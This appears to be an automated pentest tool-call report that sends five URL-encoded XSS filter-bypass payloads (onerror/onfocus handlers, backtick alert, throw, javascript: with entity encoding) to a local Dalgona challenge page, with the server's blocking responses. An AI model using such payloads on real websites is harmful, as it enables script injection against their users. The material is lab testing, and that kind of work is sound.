# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-4-1
- **Identifier**: xss_no_paren_bypass_test
- **Call ID**: 3ENw4pMrhb3xVtn3LaoZSO2EQiU

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32808
concurrent: 5
delay-seconds: 0
https: auto
keyword: flag
max-body-size: 8192
method: GET
paths: |-
    /page?name=%22%20onerror%3Dalert%60XSS%60%20autofocus%3D%22
    /page?name=%22%20onfocus%3Dalert%60XSS%60%20autofocus%3D%22
    /page?name=%22%20onerror%3Dwindow.onerror%3Dalert%60XSS%60%20autofocus%3D%22
    /page?name=%22%20onerror%3Dthrow%20new%20Error%60XSS%60%20autofocus%3D%22
    /page?name=%22%20onerror%3Dlocation%3D%27javascript:alert%26%2340%3B%26%2339%3BXSS%26%2339%3B%26%2341%3B%27%20autofocus%3D%22
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [4/5] /page?name=%22%20onerror%3Dthrow%20new%20Error%60XSS%60%20autofocus%3D%22 -> Status: 200, Size: 821 bytes
[info] [2/5] /page?name=%22%20onfocus%3Dalert%60XSS%60%20autofocus%3D%22 -> Status: 200, Size: 817 bytes
[info] [5/5] /page?name=%22%20onerror%3Dlocation%3D%27javascript:alert%26%2340%3B%26%2339%3BXSS%26%2339%3B%26%2341%3B%27%20autofocus%3D%22 -> Status: 200, Size: 826 bytes
[info] [3/5] /page?name=%22%20onerror%3Dwindow.onerror%3Dalert%60XSS%60%20autofocus%3D%22 -> Status: 200, Size: 817 bytes
[info] [1/5] /page?name=%22%20onerror%3Dalert%60XSS%60%20autofocus%3D%22 -> Status: 200, Size: 817 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2410642482.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #4 ---
Path: /page?name=%22%20onerror%3Dthrow%20new%20Error%60XSS%60%20autofocus%3D%22
Status: 200
Size: 821 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:22:26 GMT
Content-Length: 821


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'throw'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." ><img src="">
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
Path: /page?name=%22%20onfocus%3Dalert%60XSS%60%20autofocus%3D%22
Status: 200
Size: 817 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:22:26 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '`'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." ><img src="">
                </form>
            </div>
        </div>
    </html>


--- Request #5 ---
Path: /page?name=%22%20onerror%3Dlocation%3D%27javascript:alert%26%2340%3B%26%2339%3BXSS%26%2339%3B%26%2341%3B%27%20autofocus%3D%22
Status: 200
Size: 826 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:22:26 GMT
Content-Length: 826


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'javascript'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." ><img src="">
                </form>
            </div>
        </div>
    </html>


--- Request #3 ---
Path: /page?name=%22%20onerror%3Dwindow.onerror%3Dalert%60XSS%60%20autofocus%3D%22
Status: 200
Size: 817 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:22:26 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '`'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." ><img src="">
                </form>
            </div>
        </div>
    </html>


--- Request #1 ---
Path: /page?name=%22%20onerror%3Dalert%60XSS%60%20autofocus%3D%22
Status: 200
Size: 817 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:22:26 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '`'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." ><img src="">
                </form>
            </div>
        </div>
    </html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 4      /page?name=%22%20onerror%3Dthrow%20new%20Erro...   200      821       
[info] 2      /page?name=%22%20onfocus%3Dalert%60XSS%60%20a...   200      817       
[info] 5      /page?name=%22%20onerror%3Dlocation%3D%27java...   200      826       
[info] 3      /page?name=%22%20onerror%3Dwindow.onerror%3Da...   200      817       
[info] 1      /page?name=%22%20onerror%3Dalert%60XSS%60%20a...   200      817       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
